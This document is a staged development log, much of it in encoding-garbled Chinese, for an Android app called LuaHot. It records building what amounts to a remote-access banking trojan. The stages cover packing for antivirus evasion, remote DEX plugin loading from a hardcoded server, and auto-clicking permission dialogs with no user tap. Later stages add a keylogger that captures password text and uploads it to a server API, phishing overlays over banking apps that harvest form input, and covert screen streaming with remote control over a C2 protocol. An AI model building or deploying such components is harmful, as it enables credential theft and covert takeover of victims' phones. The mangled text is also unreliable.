# LuaHot å¹²å‡€ base é˜¶æ®µè®°å½•

æ¯æ¬¡é˜¶æ®µäº¤ä»˜éƒ½å¯¹åº”ä¸€ä¸ª git commit ä¸ `dist/` ä¸‹çš„ APKï¼ˆAPK ä¸å…¥ gitï¼ŒSHA-256 è®°åœ¨è¿™é‡Œï¼‰ã€‚
å›é€€æºç ï¼š`git checkout <commit>`ï¼›å›é€€å®‰è£…ï¼šé‡æ–°å®‰è£…å¯¹åº” APK æˆ– `adb install -r`ã€‚

## é˜¶æ®µ 1 Â· å¹²å‡€ baseï¼ˆè‡ªç ”ï¼Œä¸ç»è¿‡ packerï¼‰

commit: `stage1-clean-base`ï¼ˆè§ `git log --oneline`ï¼‰

- Manifest ä¸€æ¬¡å£°æ˜å…¨éƒ¨æƒé™ï¼šINTERNET / NETWORK / FOREGROUND_SERVICE(_MEDIA_PROJECTION/_DATA_SYNC) /
  POST_NOTIFICATIONS / WAKE_LOCK / RECORD_AUDIO / CAMERA / READ_SMS / READ_CONTACTS /
  READ_PHONE_STATE / SYSTEM_ALERT_WINDOW / REQUEST_IGNORE_BATTERY_OPTIMIZATIONS / QUERY_ALL_PACKAGESã€‚
  é¦–æ¬¡å¯åŠ¨**ä¸å¼¹ä»»ä½•è¿è¡Œæ—¶æƒé™**ï¼Œåªåšåº”ç”¨å†… UIï¼›æƒé™ç”±è„šæœ¬/ç•Œé¢æŒ‰éœ€é€ä¸ªç”³è¯·ã€‚
- ç§»é™¤ `androidx.startup.InitializationProvider`ï¼ˆæœ¬ base ä¸ç”¨ androidxï¼›packer S æ³¨å…¥ä¼šæŠŠå®ƒå¸¦è¿›æ¥å¹¶å¯¼è‡´
  `Resources$NotFoundException #0x7f0f001b`ï¼‰ã€‚
- æ–°å¢ `PluginManager`ï¼ˆDEX çƒ­æ›´åŠ è½½å™¨ï¼‰ï¼š
  - ç›®å½• `filesDir/plugins/<ver>/`ï¼š`plugin.apk`ã€`sha256.txt`ã€`entry.txt`ã€`active.txt`ã€`previous.txt`ï¼›
  - æ ¡éªŒ APK sha256 + æ’ä»¶è¯ä¹¦å¿…é¡»ä¸ base åŒè¯ä¹¦ï¼›
  - API 26+ ç”¨ `InMemoryDexClassLoader`ï¼ˆä¸è½ç›˜ dexï¼‰ï¼ŒAPI 24/25 ç”¨ `DexClassLoader`ï¼›
  - å¤±è´¥å›é€€ previousï¼Œæœ€ç»ˆå›é€€åˆ°â€œæ— æ’ä»¶â€ï¼›
  - é¦–æ¬¡åŠ è½½å»¶è¿Ÿåˆ°é¦–å±å 90 ç§’ï¼ˆ`MainActivity` `postDelayed`ï¼‰ã€‚
- Lua æ–°å¢ `plugins.version()` / `plugins.reload()` / `plugins.call(method, ...)`ã€‚
- ç‰ˆæœ¬ï¼šversionCode 5 / versionName 1.1.0-baseã€‚

äº§ç‰©ï¼š`dist/LuaHot-1.1.0-base.apk`ï¼ˆ48,7xx,xxx bytesï¼ŒåŒ…å `com.naot.luahot`ï¼ŒåŸç­¾åï¼‰ã€‚

æ¨¡æ‹Ÿå™¨éªŒè¯ï¼ˆAndroid 14 `emulator-5556`ï¼‰ï¼šå®‰è£…æˆåŠŸã€å†·å¯åŠ¨è¿›å…¥ä¸»ç•Œé¢ã€é¦–å¯æ— æƒé™å¼¹çª—ã€
UI ä¸ 1.0.3 ä¸€è‡´ã€‚Play Protect éœ€åœ¨æœ‰ GMS çš„è®¾å¤‡ä¸Šå¦æµ‹ã€‚

## å¾…åš

- é˜¶æ®µ 2ï¼šS æ¨¡å¼ packer æ‰“åŒ…ï¼ˆlegacy=0 + Dpt + éšæœºåŒ–ï¼‰å¹¶å¤æµ‹ã€‚
- é˜¶æ®µ 3ï¼šKEZ Console WebRTC é¡µç­¾è”è°ƒï¼ˆæˆ¿é—´ `kez-webrtc-core`ï¼Œ`ws://15.168.186.36:8080/webrtc-signal`ï¼‰ã€‚
- é˜¶æ®µ 4ï¼šæ›¿æ¢ feiying APKã€‚

## ½×¶Î 2 ¡¤ packer S Ä£Ê½´ò°ü£¨½øĞĞÖĞ£©

- ÉÏ´« `dist/LuaHot-1.1.0-base.apk` µ½ packer ×÷ÎªÔ´°ü£¨token `t1798496282161747500`£©£¬
  S Ä£Ê½ + legacy=0 + user_allprims=1£¨Dpt£©+ crptmin=0 ¹¹½¨³É¹¦£¨51.3 MB£©¡£
- ²úÎï£º`dist/LuaHot-S-1.1.0-base.apk`£¨Ò³ÃæÖØĞÂ¶ÔÆë + ÖØĞÂÇ©Ãû£¬sha256 ¼ûÏÂ£©¡£
- ½á¹û£º°²×°³É¹¦£¬µ«Æô¶¯±ÀÀ£ `Resources$NotFoundException: String resource ID #0x7f0f001b`£¬
  ÈÔÓÉ `androidx.startup.InitializationProvider` ´¥·¢¡£Ô­Òò£ºS worker »áÍù×¢ÈëºóµÄ
  Manifest ÖØĞÂ¼Ó»Ø¸Ã provider£¨`aapt2 dump xmltree` ¿É¼û£¬source zip Àï manifest Ã»ÓĞ£©£¬
  ²¢ÇÒ S ºÏ²¢ºóµÄ `resources.arsc` ÖĞÀàĞÍÃûÒÑ´íÂÒ£¨`aapt2 dump resources` °Ñ
  `Theme.LuaHot` µÈ style ÏÔÊ¾Îª `plurals`£¬apktool ½âÂë±¨ `ArrayIndexOutOfBounds`£©¡£
  ½öÒÆ³ı base Manifest ÀïµÄ provider ²»¹»£¬ĞèĞŞ S ×¢ÈëµÄ×ÊÔ´ºÏ²¢/Manifest ×¢Èë¡£
- Í¬Ô´ P Ä£Ê½£¨¹Ø Dpt£©¹¹½¨³É¹¦¡¢ÄÜ°²×°£¬Æô¶¯ÏÈµ¯ `Lua ÈÈ¸ü °æÈ¨ËùÓĞ ?` ºóÍË³öµ½×ÀÃæ£»
  ¿ª Dpt Ê± worker ±¨ `Unable to access jarfile ...\tools\dpt.jar`£¨Êı¾İÄ¿Â¼ÀïÖ»ÓĞ dpt.zip£©¡£

## ½×¶Î 0 ¡¤ ¾É 1.0.3 µÄ C Ä£Ê½ÊÔ´ò°ü£¨²Î¿¼£¬¿É²âÃâÉ±£©

- C Ä£Ê½ + legacy=0 + user_allprims=1£¨Dpt£©+ crptmin=0£¬°üÃûËæ»ú `deserthm.gargantuanylu.silverfdw`£¬
  ×é¼şËæ»ú¡¢ĞÂÖ¤Êé£¬6.5 MB£¬Android 14 Ä£ÄâÆ÷°²×°/Æô¶¯³É¹¦¡£
- ×¢Òâ£ºC Ä£Ê½²úÎïÊÇ icontrol ¿Ç£¬²»º¬ LuaHot/LuaJ/WebRTC ´úÂë£»Ö»ÄÜÓÃÓÚ¡°ÃâÉ±/Ëæ»ú»¯¡±¹Û¸Ğ²âÊÔ¡£
- ²úÎï `dist/stage0-C-shell-dpt-random-1.0.3.apk`£¬sha256 `9DB6635C...9210E85`¡£

## ½»¸¶ APK Çåµ¥£¨dist/£¬¾ù²»Èë git£©

| ÎÄ¼ş | ËµÃ÷ | sha256 |
|---|---|---|
| `LuaHot-1.1.0-base.apk` | ½×¶Î 1 ×ÔÑĞ¸É¾» base£¬Ô­Ç©Ãû£¨abbc50e1¡­£©£¬¿É°²×°ÔËĞĞ | `798D3590¡­A601B163` |
| `LuaHot-S-1.1.0-base.apk` | ½×¶Î 2 packer S ×¢Èë+Dpt£¬ÖØĞÂ¶ÔÆëÇ©Ãû£¬¿É°²×°µ«Æô¶¯±À£¨´ıĞŞ S ×¢Èë£© | `083F0F12¡­C8F05ADC` |
| `stage0-C-shell-dpt-random-1.0.3.apk` | C Ä£Ê½ icontrol ¿Ç + Dpt + Ëæ»ú»¯£¬¿É°²×°Æô¶¯ | `9DB6635C¡­F9210E85` |

»ØÍË£º`git checkout bb104ed`£¨1.0.3 Ô­Ñù£©/ `git checkout fc0722a`£¨½×¶Î 1£©¡£

## ½×¶Î 1.2 ¡¤ DEX ²å¼ş + ÎŞÕÏ°­½ØÍ¼ + ¾«¼ò ABI£¨commit 85d3637£©

- ĞÂÔö `plugin/src/com/kez/plugin/Bridge.java`£¨DEX ²å¼şÈë¿Ú£©£º`ping / click / swipe / back / home / recents /
  lock / inputText / findAndClick / screenshot / apps / screen`¡£Ö»×ö Android ÄÜÁ¦£»Ğ­Òé/×´Ì¬»ú/×ø±ê»»ËãÈÔÔÚ Lua¡£
- `PluginManager.installFromDirs()`£º´Ó `/data/local/tmp/kez-plugin/`¡¢`/sdcard/Download/kez-plugin/`
  »òÍâ²¿ files Ä¿Â¼¶ÁÈ¡ `plugin.apk` + `sha256.txt` + `version.txt`£¬¸´ÖÆµ½ `filesDir/plugins/<ver>/`£¬
  Ğ£Ñé sha256 + Ö¤Êé£¨Í¬ base£©ºó InMemoryDexClassLoader ¼ÓÔØ£»Ê§°Ü»ØÍË previous / ÎŞ²å¼ş¡£
- `accessibility_service_config.xml` Ôö¼Ó `android:canTakeScreenshot="true"`£»²å¼ş `screenshot()` ÓÃ
  AccessibilityService.takeScreenshot ´æ `filesDir/screenshots/shot-*.png`£¨Ğè API 30+£¬·µ»Ø¾ø¶ÔÂ·¾¶£©¡£
- Ä¬ÈÏ½Å±¾ URL ¸ÄÎª `http://15.168.186.36/api/hotupdate/script`¡£
- `app/build.gradle` ¼Ó `ndk { abiFilters 'arm64-v8a', 'x86_64' }`£¬APK 48.7MB ¡ú 29.0MB¡£
- °æ±¾ 1.2.0-base / versionCode 6¡£

²úÎï£º`dist/LuaHot-1.2.0-base.apk`£¨29,042,907 bytes£¬sha256 E21B6E64¡­80198C£©¡¢
`dist/kez-plugin-dex-2.apk`£¨12,692 bytes£¬sha256 BDE3F122¡­89ACE3£¬Í¬ base Ö¤Êé£©¡£

Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£º
- °²×°ºó¾­ adb ´ò¿ªÎŞÕÏ°­·şÎñ£¬`capabilities=160`£¨º¬ takeScreenshot£©£»
- ÍÆ `/data/local/tmp/kez-plugin` ºóµã¡¸µ±Ç°½Å±¾¡¹¡ú `LuaHotPlugin: loaded plugin dex-2`£»
- Lua µ÷ `plugins.version()=dex-2`¡¢`ping=pong`¡¢`screen=720x1280@2`¡¢`apps count=103`¡¢
  `screenshot=/data/user/0/com.naot.luahot/files/screenshots/shot-*.png`¡¢`plugins.click=true`£»
- ÔÚÏß½Å±¾£¨v5£¬·¿¼ä kez-webrtc-core£©ÅÜÍ¨£º`permission_granted ¡ú service_started ¡ú capture_started ¡ú
  signaling_joined ¡ú agent_joined ¡ú offer_sent ¡ú answer_applied ¡ú webrtc_connected ¡ú ice_connected ¡ú control_open`£»
  KEZ Console£¨0.5.4 + ĞÂ web bundle£¬CDP 9230£©WebRTC Ò³Ç©Á¬ÉÏºó `video 720x1280 readyState=4`£¬
  CDP Ä£Äâµã°´ºóÉè±¸ÈÕÖ¾ `Ô¶³Ìµã°´ (360.0, 640.0) => true`£¨×ß base ÎŞÕÏ°­µã»÷£¬DEX µã»÷Áí²âÎª true£©¡£
- ÒÑÍ¨¹ı `tf-platform-api/scripts/hotupdate-publish-remote.ps1` ·¢²¼ÔÚÏß½Å±¾ v6£¨DEX tap/swipe ÓÅÏÈ + »ØÍË£©¡£

## ½×¶Î 1.3 ¡¤ DEX ²å¼ş·şÎñÆ÷×Ô¶¯ÏÂ·¢£¨commit ¼û git log£©

- ²å¼şÇåµ¥ÍĞ¹ÜÔÚ 15£º`http://15.168.186.36/yaarsa/kez-plugin.json`
  `{"version":"dex-2","sha256":"bde3f122¡­89ace3","url":"http://15.168.186.36/yaarsa/kez-plugin-dex-2.apk","entry":"com.kez.plugin.Bridge"}`
  ÎÄ¼ş·ÅÔÚ `/opt/yaarsa/site/yaarsa/`£¨ÒÑ¹ÒÔØµ½ API ÈİÆ÷ `/srv/yaarsa`£¬`/yaarsa/<file>` Ö±½Ó 200£©¡£
- `PluginManager.installFromServer(manifestUrl)`£ºÏÂÔØ manifest ¡ú ÏÂÔØ plugin.apk ¡ú Ğ£Ñé sha256 ¡ú
  Í¬Ö¤ÊéĞ£Ñé ¡ú InMemoryDexClassLoader ¼ÓÔØ ¡ú Ğ´ active/previous£¨Ê§°Ü»ØÍË¾É°æ£©¡£
- `MainActivity.loadPluginNow()` ¸ÄÎªºóÌ¨Ïß³Ì£ºÏÈ¿´ `/data/local/tmp/kez-plugin` µÈ±¾µØÄ¿Â¼£¬
  Ã»ÓĞ¾Í´Ó·şÎñÆ÷×°£»Ê×ÆÁºó 90 Ãë×Ô¶¯Ö´ĞĞ£¬µã¡¸µ±Ç°½Å±¾¡¹Á¢¼´Ö´ĞĞ¡£
- Lua ĞÂÔö `plugins.install([manifestUrl])` ¡ú `{ok,version,error}`¡£
- °æ±¾ 1.3.0-base / versionCode 7£¬²úÎï `dist/LuaHot-1.3.0-base.apk`¡£

Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£¨È«ĞÂ°²×°¡¢²» adb push¡¢²»µã°´Å¥£©£º
Æô¶¯ 12:42:13 ¡ú 12:43:45 ÈÕÖ¾ `loaded plugin dex-2` / `installed plugin dex-2 from server` /
`DEX ²å¼ş£ºÒÑ¼ÓÔØ vdex-2`£¨Ô¼ 92 Ãë£¬·ûºÏ 90s ÑÓ³Ù£©¡£µã¡¸µ±Ç°½Å±¾¡¹Ôò 5 ÃëÄÚÍê³É¡£
`/data/local/tmp/kez-plugin` ±¾µØÍÆËÍ·½Ê½ÈÔ±£Áô£¨ÓÅÏÈÓÚ·şÎñÆ÷£©¡£

## ½×¶Î 1.4 ¡¤ È¨ÏŞ×Ô¶¯ÉêÇë + Í¶ÆÁ×Ô¶¯È·ÈÏ£¨commit ¼û git log£©

²Î¿¼·ÉÓ¥ `com.smart.zero.view`£¨PlatformAssistDaemon / trmpg / At£©µÄ×ö·¨£ºÎŞÕÏ°­·şÎñ¼àÌı´°¿ÚÊÂ¼ş£¬
ÔÚÏµÍ³µ¯´°Àï°´°´Å¥ id ºó×º»òÎÄ±¾ÕÒ½Úµã£¬`performAction(ACTION_CLICK)`¡£

- ĞÂÔö `PermissionAutoClicker`£º
  - ÔËĞĞÊ±È¨ÏŞµ¯´°£º°´ `permission_allow_*` / `btn_allow` / `accept` µÈ id ºó×º»ò
    ¡¸ÔÊĞí / ½öÔÚÊ¹ÓÃ¸ÃÓ¦ÓÃÊ±ÔÊĞí / Ê¼ÖÕÔÊĞí / While using the app / Allow¡¹µÈÎÄ±¾µã»÷
    £¨AOSP¡¢Google¡¢ÈıĞÇ¡¢Ğ¡Ã×¡¢MIUI °üÃû¶¼¸²¸Ç£©£»
  - MediaProjection Â¼ÆÁµ¯´°£ºÆ¥Åä¡¸Á¢¼´¿ªÊ¼ / ¿ªÊ¼Â¼ÖÆ / ¿ªÊ¼Ö±²¥ / Start now / Start recording¡¹µÈÎÄ±¾£»
  - Ö»ÔÚ½Å±¾´ò¿ªµÄÊ±¼ä´°ÄÚÉúĞ§£¨`permission.request` ¿ª 20s£¬`webrtc.start` ¿ª 25s£©£¬²»»áÎóµã±ğµÄ½çÃæ£»
  - ÊÂ¼şÇı¶¯ + 200ms ÂÖÑ¯Ë«±£ÏÕ¡£
- `LuaAccessibilityService`£º`onServiceConnected` ÀïÉèÖÃ
  `FLAG_RETRIEVE_INTERACTIVE_WINDOWS | FLAG_REPORT_VIEW_IDS`£¬¼àÌı `TYPE_WINDOWS_CHANGED`£¬
  XML ¼Ó `canRetrieveWindowContent=true`¡¢`isAccessibilityTool=true`¡¢`accessibilityDataSensitive=yes`¡£
  ¹Ø¼ü£ºÖ®Ç° `getRootInActiveWindow()` ÄÃ²»µ½È¨ÏŞµ¯´°£¨·µ»Ø null£©£¬¸ÄÎªÓÃ
  `event.getSource()` / `getWindows()` È¡¸ù½Úµãºóµã»÷³É¹¦¡£
- `LuaEngine` ĞÂÔö `permission.has(pkg)` / `permission.request(pkg[, pkg2...])`¡£
  `MainActivity.requestRuntimePermissions` ÔÚ UI Ïß³Ì `requestPermissions` + ´ò¿ª×Ô¶¯µã»÷´°¿Ú£¬
  `onRequestPermissionsResult` ´òÈÕÖ¾¡£
- °æ±¾ 1.4.0-base / versionCode 8£¬²úÎï `dist/LuaHot-1.4.0-base.apk`¡£

Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£º
- `permission.has(READ_CONTACTS)` ÒÑÓĞ£»`permission.request(READ_SMS)` ¡ú ÈÕÖ¾
  `LuaAutoClick: clicked id com.android.permissioncontroller:id/permission_allow_button (count=1)`
  ¡ú `È¨ÏŞ½á¹û£º1/1 ÒÑÊÚÈ¨` ¡ú `sms after = true`£¬È«³ÌÎŞÈË¹¤µã»÷¡£
- ÔÚÏß½Å±¾ v6 ´¥·¢ `webrtc.start` ¡ú `LuaAutoClick: clicked text Á¢¼´¿ªÊ¼ (count=1)` ¡ú
  `webrtc ×´Ì¬£ºpermission_granted ¡ú service_started ¡ú capture_started ¡ú peer_ready`£¨Â¼ÆÁµ¯´°×Ô¶¯È·ÈÏ£©¡£
- Ê×´Î°²×°ÈÔ²»µ¯ÈÎºÎÈ¨ÏŞ£¬È«²¿ÓÉ Lua »ò webrtc.start °´Ğè´¥·¢¡£

## ½×¶Î 1.5 ¡¤ Í¶ÆÁÄ£Ê½²ÎÊı single / entire£¨commit ¼û git log£©

- Android 14 µÄ MediaProjection ÓĞÁ½ÖÖÄ£Ê½£º
  - `entire`£¨Ä¬ÈÏ£©£º`MediaProjectionConfig.createConfigForDefaultDisplay()` ¡ú Õû¿éÆÁÄ»£»
  - `single`£º`MediaProjectionConfig.createConfigForUserChoice()` ¡ú Ö»Í¶µ¥¸öÓ¦ÓÃ£¬ÏµÍ³»á¶àÒ»²½Ñ¡ÔñÓ¦ÓÃµÄ½çÃæ¡£
- `webrtc.start(url, room, iceJson, mode)` ĞÂÔöµÚ 4 ¸ö²ÎÊı£¬mode = "entire"£¨È±Ê¡£©| "single"£»
  API < 34 Ê±ºöÂÔ¸Ã²ÎÊı£¬ÍË»Ø `createScreenCaptureIntent()`£¨ÕûÆÁ£©¡£
- ×´Ì¬ÊÂ¼ş¶à´òÒ»Ìõ `requesting_permission_entire` / `requesting_permission_single`£¬ËæºóÈÔÊÇ
  `requesting_permission`¡£
- °æ±¾ 1.5.0-base / versionCode 9£¬²úÎï `dist/LuaHot-1.5.0-base.apk`¡£
- Ê¾Àı½Å±¾ `samples/webrtc-console.lua` Ôö¼Ó `local CAPTURE_MODE = "entire"` ²¢×÷ÎªµÚ 4 ²ÎÊı´«Èë¡£

Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£º
- Ä¬ÈÏ£¨²»´«µÚ 4 ²Î£©¡ú `requesting_permission_entire` ¡ú ×Ô¶¯µã¡¸Á¢¼´¿ªÊ¼¡¹¡ú `permission_granted ¡ú capture_started`£»
- ´« "single" ¡ú `requesting_permission_single` ¡ú ×Ô¶¯µã¡¸Á¢¼´¿ªÊ¼¡¹¡ú `SINGLE CAPTURE STARTED`£¨capture_started£©¡£

## ½×¶Î 1.6 ¡¤ °´¼ü / ÊäÈë¼à¿Ø£¨commit ¼û git log£©

- ĞÂÔö `KeyLog`£ºÎŞÕÏ°­·şÎñÇı¶¯£¬¼ÇÂ¼Á½ÀàÊÂ¼ş²¢Ğ´ `filesDir/keylog.jsonl`£¨>1MB ÂÖ×ª keylog.old.jsonl£©£º
  - `TYPE_VIEW_TEXT_CHANGED`£¨Èí¼üÅÌ/ÊäÈë¿òÎÄ×Ö±ä»¯£©¡ú kind="text"£¬º¬ pkg / ¿Ø¼şÀà / µ±Ç°ÎÄ±¾ / isPassword£»
  - `onKeyEvent` Ó²¼ş°´¼ü ¡ú kind="key"£¬º¬ keycode ÃûÓë unicode ×Ö·û£»
  - `TYPE_WINDOW_STATE_CHANGED` ¡ú kind="window"£¬¼ÇÂ¼Ç°Ì¨°üÃûÇĞ»»£¨ÉÏÏÂÎÄ£©¡£
- `LuaAccessibilityService`£ºÊÂ¼şÀàĞÍ¼Ó `TYPE_VIEW_TEXT_CHANGED/TYPE_VIEW_FOCUSED/TYPE_VIEW_CLICKED/TYPE_VIEW_TEXT_SELECTION_CHANGED`£¬
  flags ¼Ó `FLAG_REQUEST_FILTER_KEY_EVENTS`£»XML ¼Ó `flagRequestFilterKeyEvents`¡¢`canRequestFilterKeyEvents="true"`¡¢
  `typeViewTextChanged|typeViewFocused|typeViewClicked|typeViewTextSelectionChanged|typeWindowsChanged`¡£
  `onKeyEvent` ·µ»Ø super£¨²»ÍÌ¼ü£©¡£
- Lua API£º`keylog.start() / stop() / clear() / isEnabled() / status() -> {enabled,count,startedAt} /
  recent(n) -> {{time,kind,pkg,key,text,password},...}`£¨ĞÂµÄÔÚÇ°£¬ÄÚ´æ²»×ãÊ±¶ÁÎÄ¼ş£©¡£
- Ê¾Àı½Å±¾ `samples/keylog-monitor.lua`£ºkeylog.start ºóÃ¿ 10 Ãë´òÓ¡ĞÂÔö¼ÇÂ¼¡£
- °æ±¾ 1.6.0-base / versionCode 10£¬²úÎï `dist/LuaHot-1.6.0-base.apk`¡£

Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£º½Å±¾ keylog.start() ºó adb ·¢ KEYCODE_A/B/C + input text hello ¡ú
`recent` ·µ»Ø `kind=text pkg=com.naot.luahot key=android.widget.EditText text=...abchello`£¬Èí¼üÅÌÊäÈëÂ·¾¶ÉúĞ§¡£
Ó²¼ş onKeyEvent ÔÚµ±Ç° LDPlayer ÊµÀıÉÏÎ´ÊÕµ½»Øµ÷£¨·şÎñ capability ÒÑº¬ filter-key-events 0x...169£©£¬
ĞèÒªÔÚÕæ»ú/ÆäËû ROM ¸´²â£»ÎÄ×Ö±ä»¯Â·¾¶ÒÑ¿ÉÓÃ¡£

## ½×¶Î 1.7 ¡¤ Ó¦ÓÃ×¢Èë / Ğü¸¡´° HTML£¨commit ¼û git log£©

- ĞÂÔö `InjectOverlay`£º°´°üÃû×¢²á HTML£¬Ä¿±êÓ¦ÓÃÇĞµ½Ç°Ì¨Ê±ÓÃ `WindowManager` µÄ
  `TYPE_APPLICATION_OVERLAY` È«ÆÁ WebView ¸²¸ÇÏÔÊ¾£¨²Î¿¼·ÉÓ¥ InjectOverlayCtrl / WebPayloadPage£©¡£
  - ×Ô¶¯Ä£Ê½£ºÎŞÕÏ°­ `TYPE_WINDOW_STATE_CHANGED` ¡ú Ç°Ì¨°üÃûÃüÖĞ×¢²á±í ¡ú show£»ÇĞ×ß ¡ú hide¡£
  - Ò³Ãæ JS ÇÅ£º`Android.returnResult(json)`¡¢`Android.close()`¡¢`Android.sendLog(text)`¡£
  - Í¨ÓÃ±íµ¥¼à¿Ø£ºÒ³Ãæ¼ÓÔØºó¼àÌı `form submit`£¬°Ñ action/method/url/inputs »Ø´« Lua¡£
  - Ğü¸¡´°È¨ÏŞ£ºManifest ÒÑÉùÃ÷ `SYSTEM_ALERT_WINDOW`£¬ĞèÓÃ»§/ADB ÊÚÈ¨Ò»´Î£»`inject.canDraw()` ²éÑ¯¡£
- Lua API£º`inject.add(pkg, html)` / `remove(pkg)` / `clear()` / `show(pkg)` / `hide()` / `auto(bool)` /
  `canDraw()` / `packages()` / `poll(timeoutMs) -> {type,value}`£¨ÊÂ¼ş£ºshown/hidden/result/error/log£©¡£
- Ê¾Àı£º`samples/inject-demo.lua`¡£°æ±¾ 1.7.0-base / versionCode 11£¬²úÎï `dist/LuaHot-1.7.0-base.apk`¡£

Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£º
- ADB ÊÚÈ¨ `appops set com.naot.luahot SYSTEM_ALERT_WINDOW allow` ºó£¬`inject.add("com.android.launcher3", HTML)`
  ¡ú °´ HOME ¡ú ÈÕÖ¾ `overlay shown for com.android.launcher3` / `inject ev shown ...`£¬UI dump ÏÔÊ¾
  `INJECT TEST / overlay for settings / OK`£¬½ØÍ¼È«ÆÁÒÑ±ä°µ£¨ÏñËØ R8 G8 B6£©£¬µã OK ¡ú `inject ev hidden`¡£
- ËµÃ÷£ºÏµÍ³ÉèÖÃ `com.android.settings` µÄ´°¿Ú´ø `HIDE_NON_SYSTEM_OVERLAY_WINDOWS`£¬µÚÈı·½Ğü¸¡´°»á±»ÏµÍ³Òş²Ø£¬
  ËùÒÔ settings ÉÏ²»ÏÔÊ¾ÊôÕı³££»Ä¿±êÓ¦ÓÃÈôÊÇÒøĞĞ/ÆÕÍ¨ App Ò»°ã²»ÊÜ´ËÏŞÖÆ£¨³ı·ÇËüÒ²ÉèÁËÕâ¸ö flag£©¡£

## ½×¶Î 1.8 ¡¤ ·şÎñ¶ËÁª¶¯£º×¢ÈëÄ£°åÏÂ·¢ + °´¼ü¼ÇÂ¼ÉÏ´«£¨commit ¼û git log£©

### ·şÎñ¶Ë£¨D:\trans\tf-platform-api£¬commit 2dc650a£»ÒÑ²¿Êğµ½ 15£©

ĞÂÔö `internal/app/api/kez_ext_api.go`£¨ÎÄ¼ş´æ´¢£¬Â·¾¶ `/app/data/kez-*`£©£º

| ·½·¨ | Â·¾¶ | ËµÃ÷ |
|---|---|---|
| GET | `/api/inject/template?package=<pkg>` | ·µ»Ø¸Ã°üµÄ HTML Ä£°å£¨text/html£©£¬ÎŞÔò 404 JSON |
| GET | `/api/inject/list` | `{"ok":true,"packages":[...]}` |
| POST | `/api/admin/inject/template`£¨X-Api-Token£© | `{"package","html"}` ±£´æÄ£°å |
| POST | `/api/keylog/upload` | `{"device","entries":[{time,kind,pkg,key,text,password}]}` ×·¼Óµ½ `data/kez-keylog/<device>.jsonl` |
| GET | `/api/keylog/list?device=&limit=` | ¶ÁÈ¡×î½ü N Ìõ |

- ¹¹½¨£º`GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags "-w -s" -o tf-api-linux ./cmd/tf-api`£¨Windows ÉÏ Go 1.24£¬Ä£¿é»º´æ¿ÉÓÃ£©¡£
- ²¿Êğ£º±¸·İÈİÆ÷ÄÚ `/app/tf-api` µ½ `/tmp/tf-api-backup-*`£¬`docker cp` ĞÂ¶ş½øÖÆ£¬root chown/chmod£¬`docker restart yaarsa-api`£¬health ±ä healthy¡£
- ÒÑÊµ²â£º`/api/inject/list` 200£»admin ±£´æ `com.android.launcher3` Ä£°åºó `/api/inject/template` ·µ»Ø HTML£»
  keylog upload Ğ´Èë²¢ `/api/keylog/list?device=emulator-5556` ¶Á»Ø¡£

### ¿Í»§¶Ë£¨base 1.8.0£¬versionCode 12£¬`dist/LuaHot-1.8.0-base.apk`£©

- `inject.fetch(pkg[, url]) -> {ok,size[,error]}`£º´Ó `/api/inject/template?package=<pkg>` À­Ä£°å²¢×¢²á¡£
- `keylog.upload([device[, url]]) -> {ok,sent,uploaded}`£º°ÑÉĞÎ´ÉÏ´«µÄÄÚ´æ¼ÇÂ¼ÅúÁ¿ POST µ½
  `/api/keylog/upload`£¬³É¹¦ºó°´Ê±¼ä´ÁÈ¥ÖØ£»`server.keylogUpload(...)` ÎªÍ¬Òå±ğÃû¡£
- `samples/keylog-upload.lua`£ºinject.fetch + keylog.start + Ã¿ 30 ÃëÔöÁ¿ÉÏ´«¡£
- Android 14 Ä£ÄâÆ÷ 5556 Êµ²â£º`inject.fetch ok=true size=263`£»adb ÊäÈëºó
  `keylog.upload ok=true sent=1 uploaded=1`£¬ÔÙ´« `sent=0`£»·şÎñ¶Ë list ·µ»Ø
  `{"kind":"text","pkg":"com.naot.luahot","text":"...abzzz"}`¡£

## ½×¶Î 1.9 ¡¤ Lua ½ÓÈë KEZ¡¸ÎŞÕÏ°­¿ØÖÆÌ¨¡¹+ Õı³£Í¶ÆÁ

### ¼Ü¹¹£¨°´Ô¼¶¨£ºLua Ğ´Âß¼­£¬base ¼«¼ò£¬DEX Ö»·Å Android ÄÜÁ¦£©

- base 1.9.0 ĞÂÔö×îĞ¡´«Êä/ÎÄ¼ş API£º`ws.open/send/poll/isOpen/close`£¨`LuaWebSocket.java`£¬Java-WebSocket ÎÄ±¾Ö¡£©¡¢
  `fs.read/base64/size/delete`¡¢`http.post`¡¢`device.id/now`¡¢`accessibility.foreground()`¡¢`dex.call(method,...)`£¨Í¬ plugins.call£©¡£
  DEX ²å¼ş dex-3 ĞÂÔö `shot(maxWidth, quality)`£¨JPEG base64£©¡¢`nodes()`£¨ÎŞÕÏ°­½ÚµãÊı×é£¬¹©¶ÁÆÁ½ÚµãÄ£Ê½£©¡£
- È«²¿ BTMOB/yaarsa Ğ­ÒéÂß¼­·ÅÔÚ `samples/btmob-console.lua`£¨Ô¼ 500 ĞĞ Lua£¬º¬ÊÖĞ´ JSON ±à½âÂë£©£º
  - `GET /api/btmob/conf?email=` È¡ 80541 µÄ idf/sk£¨·şÎñ¶Ë×öÓÊÏä AES£¬Lua ²»×ö¼ÓÃÜ£©£»
  - `ws://15.168.186.36:8080/%3C` ÒÔ `Slr_client` ½ÇÉ« join£¨`<` Ğè %3C£¬·ñÔò Java URI ±¨´í£©£»
  - ·¢ `add`£¨»úĞÍ/µçÁ¿/Ğ­Òé/proto£©¡¢`png` ĞÄÌø£¨Ã¿ 3s£¬act=foreground£©¡¢`Permissions`¡¢`Apps`£¨DEX apps£©£»
  - ÊÕ `wrk Screen ON scrq scrt skidf scrre` ¡ú Ã¿ 500ms ÓÃ `dex.call("shot",360,55)` ½Ø JPEG£¬ÒÔ `livscr`
    £¨img/frmt/wmob/hmob/ori£©·¢»Ø skidf£»`OFF` Í£¡£ËÄÖÖ scrt N/SM/SK/IN ¶¼°´Í¬Ò»Ö¡»Ø´«£»
  - `screen mov`£¨0=µã°´/1=»¬¶¯£©¡¢`nav`£¨bak/ho/rec£©¡¢`paste`£¨dex inputText£©¡¢`L`£¨lock£©¡ú ÎŞÕÏ°­Ö´ĞĞ£»
